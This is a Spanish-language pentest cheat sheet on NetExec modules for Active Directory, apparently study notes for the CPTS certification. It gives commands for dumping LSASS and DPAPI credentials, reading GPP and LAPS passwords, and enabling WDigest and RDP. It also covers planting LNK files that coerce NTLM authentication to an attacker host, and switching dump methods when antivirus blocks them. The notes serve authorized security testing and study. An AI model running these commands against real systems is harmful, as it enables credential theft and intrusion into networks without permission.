---
tags:
  - windows
  - active-directory
  - netexec
  - modulos
  - post-explotacion
  - enum
  - herramientas
---
## Uso

NetExec cuenta con una biblioteca de módulos comunitarios y oficiales que cubren desde la enumeración hasta la explotación activa. Conocer los módulos más utilizados permite acelerar enormemente el proceso de pentest, automatizando tareas que de otro modo requerirían múltiples herramientas separadas.

Esta nota cubre los módulos más relevantes para el CPTS y el trabajo diario contra entornos AD.

---

## Cheat Sheet

```bash
# Listar todos los módulos disponibles
nxc smb -L
nxc ldap -L
nxc winrm -L
nxc mssql -L

# Ver opciones de un módulo
nxc smb -M <modulo> --options

# ===== MÓDULOS SMB MÁS POPULARES =====

# Enumeración de AV/EDR instalado
nxc smb <IP> -u <u> -p <p> -M enum_av

# GPP Passwords (cpassword en SYSVOL)
nxc smb <IP> -u <u> -p <p> -M gpp_password

# GPP AutoLogon (contraseñas de logon automático)
nxc smb <IP> -u <u> -p <p> -M gpp_autologin

# Spider completo de shares
nxc smb <IP> -u <u> -p <p> -M spider_plus
nxc smb <IP> -u <u> -p <p> -M spider_plus -o SHARE=Data DOWNLOAD_FLAG=True

# Dump de credenciales en memoria
nxc smb <IP> -u <u> -p <p> -M lsassy
nxc smb <IP> -u <u> -p <p> -M nanodump
nxc smb <IP> -u <u> -p <p> -M procdump
nxc smb <IP> -u <u> -p <p> -M handlekatz

# DPAPI (Credential Manager, navegadores)
nxc smb <IP> -u <u> -p <p> -M dpapi

# Habilitar/deshabilitar RDP
nxc smb <IP> -u <u> -p <p> -M rdp -o ACTION=enable
nxc smb <IP> -u <u> -p <p> -M rdp -o ACTION=disable

# Habilitar WDigest (para capturar cleartext en memoria)
nxc smb <IP> -u <u> -p <p> -M wdigest -o ACTION=enable

# Impersonar token
nxc smb <IP> -u <u> -p <p> -M impersonate

# Slinky (forzar autenticación NTLM via LNK)
nxc smb <IP> -u <u> -p <p> -M slinky -o SERVER=<ATTACKER_IP> NAME=test

# ===== MÓDULOS LDAP MÁS POPULARES =====

# Descripciones de usuarios (contraseñas hardcodeadas)
nxc ldap <IP> -u <u> -p <p> -M get-desc-users

# Machine Account Quota
nxc ldap <IP> -u <u> -p <p> -M maq

# LAPS (contraseñas de admin local)
nxc ldap <IP> -u <u> -p <p> -M laps

# Password Settings Objects
nxc ldap <IP> -u <u> -p <p> -M pso

# Verificar LDAP signing/channel binding
nxc ldap <IP> -u <u> -p <p> -M ldap-checker

# Enum de Trusts
nxc ldap <IP> -u <u> -p <p> -M enum_trusts

# BloodHound collection
nxc ldap <IP> -u <u> -p <p> --bloodhound -c All

# ===== MÓDULOS MSSQL =====
# (Ver nota dedicada de MSSQL)
```

Módulos de mayor impacto por fase:

| Fase | Módulo | Protocolo |
|---|---|---|
| Reconocimiento | `enum_av`, `spider_plus` | smb |
| Escalada info | `get-desc-users`, `gpp_password`, `gpp_autologin` | ldap/smb |
| Credenciales | `lsassy`, `nanodump`, `dpapi` | smb |
| Configuración insegura | `maq`, `laps`, `ldap-checker`, `pso` | ldap |
| Persistencia/acceso | `rdp`, `wdigest` | smb |
| Movimiento lateral | `impersonate`, `slinky` | smb |

---

## Troubleshooting

**Módulo no aparece en `nxc smb -L`**
- La instalación puede estar desactualizada: `pip3 install netexec --upgrade`
- Algunos módulos son de la versión `dev`: instalar desde GitHub si es necesario
- Verificar con `nxc --version` que se tiene NetExec y no la versión antigua de CME

**Módulo de dump (lsassy/nanodump) falla por AV**
- Cambiar método: `nxc smb <IP> -u <u> -p <p> -M lsassy -o METHOD=nanodump`
- Probar `handlekatz` o `pypykatz` como métodos alternativos en lsassy
- Ver métodos disponibles: `nxc smb -M lsassy --options`

**`gpp_password` no encuentra nada aunque SYSVOL sea accesible**
- El entorno no tiene GPP con contraseñas (parchado desde 2014)
- Buscar manualmente en SYSVOL scripts con credenciales: `-M spider_plus -o SHARE=SYSVOL`

**`get-desc-users` devuelve muchos usuarios sin contraseñas**
- Normal; solo algunos usuarios tienen contraseñas en la descripción
- Filtrar el output: `| grep -v 'DONT_REQ\|Account\|<vacío>'`

**`wdigest` habilitado pero LSASS no muestra cleartext**
- Un usuario necesita autenticarse de nuevo después de habilitar WDigest para que aparezca en memoria
- Esperar a que alguien se loguee, o forzar una autenticación
